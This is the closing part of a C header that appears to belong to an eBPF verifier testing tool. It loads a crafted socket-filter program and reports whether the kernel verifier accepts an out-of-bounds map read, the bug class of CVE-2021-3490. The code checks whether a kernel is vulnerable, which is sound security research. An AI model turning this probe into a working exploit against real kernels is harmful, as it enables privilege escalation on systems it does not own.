    /* Patch forward jumps to exit_safe */
    pb.insns[jmp_null1].off = (int16_t)(exit_safe - jmp_null1 - 1);
    pb.insns[jmp_range].off = (int16_t)(exit_safe - jmp_range - 1);
    pb.insns[jmp_null2].off = (int16_t)(exit_safe - jmp_null2 - 1);

    res.prog_len = pb.len;

    /* Try to load the program */
    struct verifier_log vlog;
    verifier_log_init(&vlog, 1);
    struct prog_load_result load = bpf_prog_load(
        BPF_PROG_TYPE_SOCKET_FILTER,
        pb.insns, pb.len, "GPL", &vlog);

    if (load.accepted) {
        res.verdict = EXPLOIT_ACCEPTED;
        bpf_close_fd(load.fd);
    } else {
        res.verdict = EXPLOIT_REJECTED;
        witness_extract_last_line(vlog.buf, res.reject_reason,
                                  (int)sizeof(res.reject_reason));
    }

    verifier_log_free(&vlog);
    bpf_close_fd(map_fd);
    return res;
}

/*
 * Run a battery of exploit probe variants to check if the kernel
 * is vulnerable to CVE-2021-3490-style OOB from inverted u32 bounds.
 *
 * Tries the canonical trigger (AND) plus OR and XOR variants,
 * since scalar32_min_max_or/xor have the same early-return bug.
 */
static inline void
run_exploit_probe_battery(int verbose)
{
    struct exploit_result er = run_exploit_probe();

    if (er.verdict == EXPLOIT_ACCEPTED) {
        printf("\n");
        printf("!!! EXPLOIT PROBE: ACCEPTED (%d insns) !!!\n", er.prog_len);
        printf("    The verifier accepted a program with OOB map read.\n");
        printf("    This kernel is vulnerable to CVE-2021-3490-style exploitation.\n");
        printf("\n");
    } else if (er.verdict == EXPLOIT_REJECTED) {
        if (verbose) {
            printf("[exploit-probe] rejected (%d insns): %s\n",
                   er.prog_len, er.reject_reason);
        } else {
            printf("[exploit-probe] kernel not vulnerable (rejected)\n");
        }
    } else {
        printf("[exploit-probe] error building probe program\n");
    }
}

#endif /* SOUNDNESS_WITNESS_H */
